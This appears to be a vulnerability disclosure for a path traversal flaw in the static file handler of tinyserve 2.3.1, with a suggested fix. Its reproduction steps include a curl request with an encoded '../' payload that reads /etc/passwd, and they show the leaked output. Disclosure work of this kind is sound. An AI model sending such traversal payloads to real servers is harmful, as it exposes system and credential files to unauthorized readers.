# Path traversal in static file handler reads files outside staticRoot

**Affected version:** tinyserve 2.3.1 (default config)

## Summary

`resolveStaticPath()` in `src/static.ts` decodes the request path with `decodeURIComponent` and passes it straight to `path.join` (src/static.ts:6). Nothing checks that the joined path stays inside `staticRoot`. An unauthenticated client can request `/static/..%2f..%2f..%2fetc%2fpasswd` and `readStaticFile()` returns the file.

`handleRequest()` in `src/server.ts` calls `readStaticFile(config.staticRoot, ...)` for every path under `/static/`, so this is reachable from any HTTP request.

## Steps to reproduce

```sh
mkdir -p public && echo hello > public/index.html
bun -e 'import("./src/server.ts").then((m) => m.start(8080))' &
curl -s --path-as-is 'http://localhost:8080/static/..%2f..%2f..%2f..%2fetc%2fpasswd' | head -3
```

Observed output:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

## Suggested fix

Resolve the path with `path.resolve(root, decoded)` and reject it unless it starts with `path.resolve(root) + path.sep`.
